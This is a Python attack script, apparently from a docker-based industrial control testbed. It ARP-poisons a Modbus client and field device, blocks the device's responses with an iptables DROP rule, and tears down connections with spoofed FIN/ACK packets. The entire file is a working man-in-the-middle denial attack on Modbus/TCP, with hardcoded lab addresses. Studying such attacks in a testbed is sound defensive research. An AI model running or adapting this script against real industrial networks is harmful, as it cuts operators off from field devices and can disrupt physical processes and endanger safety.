"""
MITM response-blocking interruption attack.

Similar to the MITM attack for interception.
After ARP-poisoning the client and field device, adds a iptables rule
to drop TCP packets from the field device to the client.
Additionally, a FIN/ACK with matching sequence number is sent to close the connection.

Needs root, NET_RAW and NET_ADMIN capabilities from the docker compose file.
"""
import signal
import subprocess
from datetime import datetime

from scapy.all import IP, TCP, Ether, Raw, sendp, sniff

from mitm_common import ArpSpoofer, decode_modbus_tcp, get_default_iface

SERVER_IP = "172.28.0.10"   # modbus-server (field device)
MASTER_IP = "172.28.0.11"   # modbus-master (legitimate client)
MODBUS_PORT = 502

DROP_RULE = ["-p", "tcp", "-s", SERVER_IP, "--sport", str(MODBUS_PORT), "-d", MASTER_IP, "-j", "DROP"]


def block_responses():
    # drop packets after sniffing 
    subprocess.run(["iptables", "-I", "FORWARD", *DROP_RULE], check=True)


def unblock_responses():
    subprocess.run(["iptables", "-D", "FORWARD", *DROP_RULE], check=False)


def handle_response(pkt, iface, master_mac):
    if not (pkt.haslayer(IP) and pkt.haslayer(TCP) and pkt.haslayer(Raw)):
        return
    if pkt[IP].src != SERVER_IP or pkt[IP].dst != MASTER_IP or pkt[TCP].sport != MODBUS_PORT:
        return  # only react to responses (server -> master); these get dropped by iptables
    if decode_modbus_tcp(bytes(pkt[Raw].load)) is None:
        return

    fin = (
        Ether(dst=master_mac)
        / IP(src=SERVER_IP, dst=MASTER_IP)
        / TCP(sport=MODBUS_PORT, dport=pkt[TCP].dport, flags="FA", seq=pkt[TCP].seq, ack=pkt[TCP].ack)
    )
    sendp(fin, iface=iface, verbose=False)

    timestamp = datetime.now().isoformat(timespec="seconds")
    print(f"[{timestamp}] dropped response to master:{pkt[TCP].dport}, closed the connection with a spoofed FIN instead")


def _raise_keyboard_interrupt(signum, frame):
    raise KeyboardInterrupt


def main():
    # restore defaults after interrupt
    signal.signal(signal.SIGTERM, _raise_keyboard_interrupt)

    iface = get_default_iface()
    timestamp = datetime.now().isoformat(timespec="seconds")
    print(f"[{timestamp}] Starting MITM response block: ARP-poisoning (master {MASTER_IP} <-> field device {SERVER_IP})")

    with ArpSpoofer(MASTER_IP, SERVER_IP, iface=iface) as mitm:
        block_responses()
        print(f"[{timestamp}] blocking field device responses to the master at the kernel level")
        try:
            sniff(
                iface=iface,
                filter=f"tcp port {MODBUS_PORT}",
                prn=lambda pkt: handle_response(pkt, iface, mitm.host_a_mac),
                store=False,
            )
        except KeyboardInterrupt:
            pass
        finally:
            unblock_responses()


if __name__ == "__main__":
    main()
